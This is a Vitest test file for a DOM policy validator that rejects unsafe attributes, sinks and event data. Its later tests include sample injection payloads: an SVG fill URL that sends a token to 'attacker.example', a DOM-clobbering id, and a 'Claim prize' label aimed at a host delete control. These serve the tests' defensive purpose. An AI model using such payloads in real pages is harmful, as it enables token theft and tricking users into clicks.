import type { Data } from "@ts0/core"
import { describe, expect, it } from "vitest"
import {
  DomError,
  normalizeDomEvent,
  validateSlotPatch,
  validateView,
  type AttrSpec,
  type DomPolicy,
} from "../src/index.js"

function makeTestPolicy(): DomPolicy<Data, Data> {
  return {
    slots: {
      root: {
        attrs: {
          role: "string",
          "data-layout": "string",
          hidden: "boolean",
        },
        vars: {
          "--pane-width": { min: 200, max: 600, unit: "px", integer: true },
          "--opacity": { min: 0, max: 1, clamp: true },
        },
      },
      "card:*": {
        attrs: {
          role: "string",
          tabindex: "tabindex",
          "aria-selected": "string",
          "data-index": "number",
          disabled: "boolean",
        },
        text: { maxLength: 32 },
      },
    },
    validateState: (s) => s as Data,
    validateEffect: (e) => e as Data,
    maxSlots: 8,
    maxAttrLength: 64,
    maxTotalViewBytes: 512,
  }
}

function expectDomError(fn: () => unknown, code: DomError["code"]): DomError {
  try {
    fn()
  } catch (err) {
    expect(err).toBeInstanceOf(DomError)
    const domErr = err as DomError
    expect(domErr.code).toBe(code)
    return domErr
  }
  throw new Error(`Expected DomError(${code}) but succeeded`)
}

describe("@ts0/dom policy validation", () => {
  it("uses enum and inclusive numeric attribute constraints", () => {
    const policy: DomPolicy<Data, Data> = {
      ...makeTestPolicy(),
      slots: {
        root: {
          attrs: {
            "data-mode": { enum: ["compact", "wide"] },
            "aria-valuenow": { type: "number", min: 0, max: 10, integer: true },
            "data-ratio": { type: "number", min: 0.1, max: 0.9 },
            tabindex: { type: "number", min: -1, max: 5 },
            href: { enum: ["/allowed"] },
            onclick: { enum: ["allow"] },
          },
        },
      },
    }
    const patch = (attrs: unknown) =>
      validateSlotPatch("root", { attrs }, policy).patch
    expect(
      patch({
        "data-mode": "compact",
        "aria-valuenow": 10,
        "data-ratio": 0.5,
        tabindex: -1,
      }).attrs
    ).toEqual({
      "data-mode": "compact",
      "aria-valuenow": "10",
      "data-ratio": "0.5",
      tabindex: "-1",
    })
    for (const attrs of [
      { "data-mode": "wide-ish" },
      { "data-mode": 1 },
      { "aria-valuenow": 0.5 },
      { "aria-valuenow": 11 },
      { "data-ratio": 0 },
      { tabindex: 5 },
      { href: "/allowed" },
      { onclick: "allow" },
    ]) {
      expectDomError(() => patch(attrs), "INVALID_PATCH")
    }
  })

  it("rejects malformed attribute schemas even when no value is supplied", () => {
    for (const spec of [
      { enum: [] },
      { enum: [1] },
      { enum: new Array(1) },
      { type: "number", min: NaN, max: 1 },
      { type: "number", min: 2, max: 1 },
      { type: "number", min: 0.1, max: 0.9, integer: true },
      { type: "number", min: 0, max: 1, integer: "yes" },
      "unrecognized",
    ]) {
      const policy = {
        ...makeTestPolicy(),
        slots: { root: { attrs: { "data-value": spec as AttrSpec } } },
      }
      expectDomError(
        () => validateSlotPatch("root", {}, policy),
        "INVALID_INPUT"
      )
    }
  })

  it("accepts schema-approved attrs, tabindex 0/-1, typed vars, and text", () => {
    const policy = makeTestPolicy()
    const view = validateView(
      {
        root: {
          attrs: { role: "region", "data-layout": "split", hidden: false },
          vars: { "--pane-width": 320.6, "--opacity": 2.5 },
        },
        "card:t1": {
          attrs: {
            role: "option",
            tabindex: 0,
            "aria-selected": "true",
            "data-index": 3,
            disabled: "",
          },
          text: "Ticket #1",
        },
      },
      policy
    )

    expect(view.root!.attrs).toEqual({ role: "region", "data-layout": "split" })
    expect(view.root!.vars).toEqual({
      "--pane-width": "321px",
      "--opacity": "1",
    })
    expect(view["card:t1"]!.attrs).toEqual({
      role: "option",
      tabindex: "0",
      "aria-selected": "true",
      "data-index": "3",
      disabled: true,
    })
    expect(view["card:t1"]!.text).toBe("Ticket #1")
  })

  it("rejects forbidden sinks unconditionally even if misconfigured into a schema", () => {
    const badPolicy: DomPolicy<Data, Data> = {
      slots: {
        root: {
          attrs: {
            onclick: "string",
            href: "string",
            src: "string",
            style: "string",
            srcdoc: "string",
            innerHTML: "string",
            contenteditable: "string",
            formaction: "string",
          },
        },
      },
      validateState: (s) => s as Data,
      validateEffect: (e) => e as Data,
    }

    for (const key of [
      "onclick",
      "href",
      "src",
      "style",
      "srcdoc",
      "innerHTML",
      "contenteditable",
      "formaction",
    ]) {
      expectDomError(
        () => validateSlotPatch("root", { attrs: { [key]: "x" } }, badPolicy),
        "INVALID_PATCH"
      )
    }
  })

  it("checks view width before walking descriptors and still checks admitted widths", () => {
    const policy = { ...makeTestPolicy(), maxSlots: 1 }
    const hidden = Object.defineProperty({ root: {} }, "hidden", {
      get: undefined,
    })
    expectDomError(() => validateView(hidden, policy), "INVALID_VIEW")
    const get = () => expect.unreachable("A view must not invoke a getter.")
    const wide = Object.defineProperty({ root: {} }, "card:1", {
      enumerable: true,
      get,
    })
    expectDomError(() => validateView(wide, policy), "BUDGET_EXCEEDED")
    expectDomError(
      () => validateView({ root: {}, [Symbol("extra")]: 1 }, policy),
      "INVALID_VIEW"
    )
    expect(validateView({ root: {} }, policy)).toHaveProperty("root")
  })

  it("rejects unlisted slots, unapproved attributes, bad tabindex, non-finite or out-of-range CSS vars, and oversized text", () => {
    const policy = makeTestPolicy()

    expectDomError(
      () => validateSlotPatch("unknown", { attrs: {} }, policy),
      "INVALID_PATCH"
    )
    expectDomError(
      () => validateSlotPatch("card:", { attrs: {} }, policy),
      "INVALID_PATCH"
    )
    expectDomError(
      () => validateSlotPatch("root", { attrs: { "data-evil": "1" } }, policy),
      "INVALID_PATCH"
    )
    expectDomError(
      () => validateSlotPatch("card:1", { attrs: { tabindex: 5 } }, policy),
      "INVALID_PATCH"
    )
    expectDomError(
      () => validateSlotPatch("card:1", { attrs: { tabindex: "1" } }, policy),
      "INVALID_PATCH"
    )
    expectDomError(
      () => validateSlotPatch("root", { vars: { "--pane-width": 50 } }, policy),
      "INVALID_PATCH"
    )
    expectDomError(
      () =>
        validateSlotPatch(
          "root",
          { vars: { "--pane-width": Number.NaN } },
          policy
        ),
      "INVALID_PATCH"
    )
    expectDomError(
      () => validateSlotPatch("root", { vars: { "--evil": 10 } }, policy),
      "INVALID_PATCH"
    )
    expectDomError(
      () => validateSlotPatch("root", { text: "not allowed" }, policy),
      "INVALID_PATCH"
    )
    expectDomError(
      () => validateSlotPatch("card:1", { text: "x".repeat(33) }, policy),
      "BUDGET_EXCEEDED"
    )
    expectDomError(
      () => validateSlotPatch("card:1", { text: "bad\0text" }, policy),
      "INVALID_PATCH"
    )

    const tooManySlots: Record<string, unknown> = {}
    for (let i = 0; i < 9; i++) {
      tooManySlots[`card:${i}`] = { attrs: { role: "option" } }
    }
    expectDomError(() => validateView(tooManySlots, policy), "BUDGET_EXCEEDED")

    const withGetter = {}
    Object.defineProperty(withGetter, "root", {
      enumerable: true,
      get() {
        return { attrs: {} }
      },
    })
    expectDomError(() => validateView(withGetter, policy), "INVALID_VIEW")
  })

  it("bounds and escapes names in view messages and preserves the structured path", () => {
    const policy: DomPolicy<Data, Data> = {
      slots: { root: {} },
      validateState: (value) => value as Data,
      validateEffect: (value) => value as Data,
    }
    const name = "label\n\r\x85\u2028\u2029" + "x".repeat(200)
    for (const view of [
      { [name]: {} },
      { root: { attrs: { [name]: true } } },
      { root: { vars: { [name]: 1 } } },
    ]) {
      const error = expectDomError(
        () => validateView(view, policy),
        "INVALID_PATCH"
      )
      expect(error.message).toContain("…")
      expect(error.message).not.toContain("x".repeat(64))
      expect(error.message).not.toMatch(/[\n\r\x85\u2028\u2029]/)
      expect(error.path?.at(-1)).toBe(name)
    }
  })

  it("normalizes events per type, derives isSelf strictly, and protects non-input values", () => {
    const divNode = { tagName: "DIV", value: "secret" }
    const inputNode = { tagName: "INPUT", value: "typed query" }

    const child = {}
    const region = {
      ...divNode,
      contains: (target: unknown) => target === child,
    }
    const keyEvent = {
      type: "keydown",
      key: "ArrowDown",
      shiftKey: true,
      ctrlKey: true,
      metaKey: true,
      altKey: true,
      clientX: 999,
      cancelable: true,
    }
    const pointerEvent = {
      ...keyEvent,
      type: "pointerdown",
      button: 1,
      clientY: 23,
    }
    const blankPayload = {
      key: "",
      shiftKey: false,
      ctrlKey: false,
      metaKey: false,
      altKey: false,
      button: 0,
      clientX: 0,
      clientY: 0,
      value: "",
      isSelf: false,
      cancelable: true,
    }
    expect(normalizeDomEvent(keyEvent, { boundNode: region })).toEqual({
      ...blankPayload,
      type: "keydown",
    })
    expect(
      normalizeDomEvent(
        { ...pointerEvent, target: inputNode },
        { boundNode: region }
      )
    ).toEqual({
      ...blankPayload,
      type: "pointerdown",
    })
    expect(
      normalizeDomEvent({ ...keyEvent, target: child }, { boundNode: region })
    ).toMatchObject({
      key: "ArrowDown",
      shiftKey: true,
      clientX: 0,
      isSelf: false,
    })
    expect(
      normalizeDomEvent(
        { ...pointerEvent, target: child },
        { boundNode: region }
      )
    ).toMatchObject({
      key: "",
      button: 1,
      clientX: 999,
      clientY: 23,
      ctrlKey: true,
      isSelf: false,
    })

    // Self match from target === boundNode, and value read from bound INPUT only on input/change
    const inputEv = normalizeDomEvent(
      { type: "input", target: inputNode, key: "a", cancelable: false },
      { boundNode: inputNode }
    )
    expect(inputEv.isSelf).toBe(true)
    expect(inputEv.value).toBe("typed query")
    expect(inputEv.key).toBe("")

    // Headless input event without allowValue leaves value empty; with allowValue reads raw.value
    expect(
      normalizeDomEvent(
        { type: "input", value: "hello", targetRef: "search" },
        { selfRef: "search" }
      ).value
    ).toBe("")
    expect(
      normalizeDomEvent(
        { type: "input", value: "hello", targetRef: "search" },
        { selfRef: "search", allowValue: true }
      )
    ).toMatchObject({ isSelf: true, value: "hello" })

    // A headless delegation keeps its payload: selfRef only decides isSelf.
    expect(
      normalizeDomEvent(
        { ...keyEvent, targetRef: "card:t2" },
        {
          selfRef: "card:t1",
        }
      )
    ).toMatchObject({
      key: "ArrowDown",
      ctrlKey: true,
      metaKey: true,
      altKey: true,
      isSelf: false,
    })
    expect(
      normalizeDomEvent(
        { ...pointerEvent, targetRef: "card:t2" },
        {
          selfRef: "card:t1",
        }
      )
    ).toMatchObject({
      button: 1,
      clientX: 999,
      clientY: 23,
      isSelf: false,
    })
    // An unbound projection keeps the payload its event type carries.
    expect(normalizeDomEvent(keyEvent).key).toBe("ArrowDown")

    // A value snapshot is self-only: a descendant input and a ref mismatch stay empty.
    const descendantInput = { ...inputNode, tagName: "INPUT" }
    const outerRegion = {
      tagName: "DIV",
      contains: (target: unknown) => target === descendantInput,
    }
    expect(
      normalizeDomEvent(
        {
          type: "input",
          target: descendantInput,
          value: "s3cret!",
          cancelable: false,
        },
        { boundNode: outerRegion, allowValue: true }
      )
    ).toMatchObject({ isSelf: false, value: "" })
    expect(
      normalizeDomEvent(
        { type: "input", targetRef: "card:t2", value: "s3cret!" },
        { selfRef: "card:t1", allowValue: true }
      )
    ).toMatchObject({ isSelf: false, value: "" })
  })

  it("keeps form field characters self-only while descendants keep shortcuts", () => {
    const password = { tagName: "INPUT", value: "s3cret!" }
    const region = {
      tagName: "DIV",
      contains: (target: unknown) => target === password,
    }
    expect(
      normalizeDomEvent(
        { type: "keydown", key: "s", target: password, cancelable: true },
        { boundNode: region }
      )
    ).toMatchObject({ key: "", isSelf: false })
    const row = { tagName: "BUTTON" }
    const rowRegion = {
      tagName: "DIV",
      contains: (target: unknown) => target === row,
    }
    expect(
      normalizeDomEvent(
        { type: "keydown", key: "ArrowDown", target: row, cancelable: true },
        { boundNode: rowRegion }
      )
    ).toMatchObject({ key: "ArrowDown", isSelf: false })
    // A headless projection carries no element, so it keeps its key.
    expect(
      normalizeDomEvent(
        { type: "keydown", key: "s", targetRef: "card:t2" },
        { selfRef: "card:t1" }
      ).key
    ).toBe("s")
  })

  it("treats a throwing containment getter as an outside target", () => {
    const guarded = {
      tagName: "DIV",
      get contains() {
        throw new Error("host getter")
      },
    }
    expect(
      normalizeDomEvent(
        { type: "keydown", key: "ArrowDown", target: {} },
        { boundNode: guarded }
      )
    ).toMatchObject({ key: "", isSelf: false })
  })

  it("enforces CSS variable bounds after integer rounding and when schema min/max are fractional", () => {
    const policy: DomPolicy<Data, Data> = {
      slots: {
        root: {
          vars: {
            "--clamped": { min: 0, max: 10.5, integer: true, clamp: true },
            "--clamped-low": {
              min: 0.4,
              max: 10.5,
              integer: true,
              clamp: true,
            },
            "--strict": { min: 0, max: 10.5, integer: true },
            "--empty-int": { min: 0.2, max: 0.8, integer: true },
          },
        },
      },
      validateState: (s) => s as Data,
      validateEffect: (e) => e as Data,
    }

    expect(
      validateSlotPatch("root", { vars: { "--clamped": 20 } }, policy).patch
        .vars["--clamped"]
    ).toBe("10")
    expect(
      validateSlotPatch("root", { vars: { "--clamped-low": 0.4 } }, policy)
        .patch.vars["--clamped-low"]
    ).toBe("1")
    expect(
      validateSlotPatch("root", { vars: { "--strict": 10.4 } }, policy).patch
        .vars["--strict"]
    ).toBe("10")

    expectDomError(
      () => validateSlotPatch("root", { vars: { "--strict": 10.5 } }, policy),
      "INVALID_PATCH"
    )
    expectDomError(
      () => validateSlotPatch("root", { vars: { "--empty-int": 0.5 } }, policy),
      "INVALID_INPUT"
    )
  })

  it("reports the rejected field, slot, and legal enum values", () => {
    const policy = {
      ...makeTestPolicy(),
      slots: {
        root: { attrs: { "data-layout": { enum: ["compact", "wide"] } } },
      },
    }
    const error = expectDomError(
      () =>
        validateView({ root: { attrs: { "data-layout": "small" } } }, policy),
      "INVALID_PATCH"
    )
    expect(error).toMatchObject({
      phase: "view",
      slot: "root",
      path: ["root", "attrs", "data-layout"],
    })
    expect(error.message).toMatch(/"data-layout".*"compact", "wide"/)
  })

  it("counts normalized projected data in UTF-16 code units", () => {
    const policy = {
      ...makeTestPolicy(),
      slots: { label: { text: true } },
      maxTotalViewBytes: 9,
    }
    const projection = { label: { text: "🌍🌍" } }
    expect(validateView(projection, policy)).toMatchObject(projection)
    const error = expectDomError(
      () => validateView(projection, { ...policy, maxTotalViewBytes: 8 }),
      "BUDGET_EXCEEDED"
    )
    expect(error.message).toContain("8 UTF-16 code units")
  })

  it("treats a null bound node as unbound for equality and value extraction", () => {
    const event = {
      type: "input",
      target: null,
      targetRef: "search",
      value: "query",
    }
    expect(normalizeDomEvent(event, { boundNode: null })).toMatchObject({
      isSelf: false,
      value: "",
    })
    expect(
      normalizeDomEvent(event, { boundNode: null, selfRef: "search" })
    ).toMatchObject({
      isSelf: true,
      value: "",
    })
    expect(
      normalizeDomEvent(event, {
        boundNode: null,
        selfRef: "search",
        allowValue: true,
      })
    ).toMatchObject({ isSelf: true, value: "query" })
  })

  it("enforces 0 | -1 tabindex cap unconditionally even when schema declares an enum, number, or boolean", () => {
    const misconfiguredPolicy: DomPolicy<Data, Data> = {
      slots: {
        strSlot: { attrs: { tabindex: { enum: ["0", "1"] } } },
        freeSlot: { attrs: { tabIndex: "string" } },
        numSlot: { attrs: { tabindex: "number" } },
        boolSlot: { attrs: { tabIndex: "boolean" } },
      },
      validateState: (s) => s as Data,
      validateEffect: (e) => e as Data,
    }

    expectDomError(
      () =>
        validateSlotPatch(
          "strSlot",
          { attrs: { tabindex: "1" } },
          misconfiguredPolicy
        ),
      "INVALID_PATCH"
    )
    expectDomError(
      () =>
        validateSlotPatch(
          "numSlot",
          { attrs: { tabindex: 5 } },
          misconfiguredPolicy
        ),
      "INVALID_PATCH"
    )
    expectDomError(
      () =>
        validateSlotPatch(
          "boolSlot",
          { attrs: { tabIndex: true } },
          misconfiguredPolicy
        ),
      "INVALID_PATCH"
    )
    expectDomError(
      () =>
        validateSlotPatch(
          "boolSlot",
          { attrs: { tabIndex: "" } },
          misconfiguredPolicy
        ),
      "INVALID_PATCH"
    )

    expectDomError(
      () =>
        validateSlotPatch(
          "freeSlot",
          { attrs: { tabIndex: "0" } },
          misconfiguredPolicy
        ),
      "INVALID_INPUT"
    )

    expect(
      validateSlotPatch(
        "strSlot",
        { attrs: { tabindex: "0" } },
        misconfiguredPolicy
      ).patch.attrs.tabindex
    ).toBe("0")
    expect(
      validateSlotPatch(
        "numSlot",
        { attrs: { tabindex: -1 } },
        misconfiguredPolicy
      ).patch.attrs.tabindex
    ).toBe("-1")
  })

  it("refuses a free string on attributes outside the allowlist", () => {
    for (const name of [
      "id",
      "name",
      "for",
      "popovertarget",
      "commandfor",
      "class",
      "type",
      "fill",
      "filter",
      "mask",
      "clip-path",
      "marker-start",
      "aria-controls",
      "aria-owns",
      "aria-labelledby",
      "ID",
      "popoverTarget",
      "Fill",
      "ARIA-Controls",
    ]) {
      const policy: DomPolicy<Data, Data> = {
        slots: { root: { attrs: { [name]: "string" } } },
        validateState: (s) => s as Data,
        validateEffect: (e) => e as Data,
      }
      const error = expectDomError(
        () => validateSlotPatch("root", { attrs: {} }, policy),
        "INVALID_INPUT"
      )
      expect(error.message).toContain(`"${name}"`)
      expect(error.message).toContain("enum")
      expect(error.path).toEqual(["root", "attrs", name])
    }
  })

  it("accepts a free string on the allowlisted attributes", () => {
    const names = [
      "data-x",
      "aria-label",
      "alt",
      "label",
      "placeholder",
      "role",
      "title",
      "value",
    ]
    const policy: DomPolicy<Data, Data> = {
      slots: {
        root: {
          attrs: Object.fromEntries(names.map((name) => [name, "string"])),
        },
      },
      validateState: (s) => s as Data,
      validateEffect: (e) => e as Data,
    }
    const attrs = Object.fromEntries(names.map((name) => [name, "url(x)"]))
    expect(validateSlotPatch("root", { attrs }, policy).patch.attrs).toEqual(
      attrs
    )
  })

  it("lets an enum name, reference, and paint attributes", () => {
    const policy: DomPolicy<Data, Data> = {
      slots: {
        root: {
          attrs: {
            id: { enum: ["guest-panel"] },
            for: { enum: ["guest-input"] },
            fill: { enum: ["currentColor"] },
          },
        },
      },
      validateState: (s) => s as Data,
      validateEffect: (e) => e as Data,
    }
    const attrs = {
      id: "guest-panel",
      for: "guest-input",
      fill: "currentColor",
    }
    expect(validateSlotPatch("root", { attrs }, policy).patch.attrs).toEqual(
      attrs
    )
    for (const [name, value] of [
      ["id", "appConfig"],
      ["for", "host-delete"],
      ["fill", "url(https://attacker.example/c?d=tok_123#g)"],
    ]) {
      expectDomError(
        () => validateSlotPatch("root", { attrs: { [name!]: value } }, policy),
        "INVALID_PATCH"
      )
    }
  })

  it("refuses URL-loading attributes even with an enum", () => {
    for (const name of ["data", "poster", "background", "Poster"]) {
      const policy: DomPolicy<Data, Data> = {
        slots: { root: { attrs: { [name]: { enum: ["/a.png"] } } } },
        validateState: (s) => s as Data,
        validateEffect: (e) => e as Data,
      }
      expectDomError(
        () =>
          validateSlotPatch("root", { attrs: { [name]: "/a.png" } }, policy),
        "INVALID_PATCH"
      )
    }
  })

  it("cannot admit the naming, reference, and paint payload through free strings", () => {
    const policy: DomPolicy<Data, Data> = {
      slots: {
        "dot:*": { attrs: { fill: "string", id: "string" } },
        label: { attrs: { for: "string" }, text: true },
      },
      validateState: (s) => s as Data,
      validateEffect: (e) => e as Data,
    }
    expectDomError(
      () =>
        validateView(
          {
            "dot:1": {
              attrs: {
                fill: "url(https://attacker.example/c?d=tok_123#g)",
                id: "appConfig",
              },
            },
            label: { attrs: { for: "host-delete" }, text: "Claim prize" },
          },
          policy
        ),
      "INVALID_INPUT"
    )
    expectDomError(
      () =>
        validateSlotPatch(
          "label",
          { attrs: { for: "host-delete" }, text: "Claim prize" },
          policy
        ),
      "INVALID_INPUT"
    )
  })
})
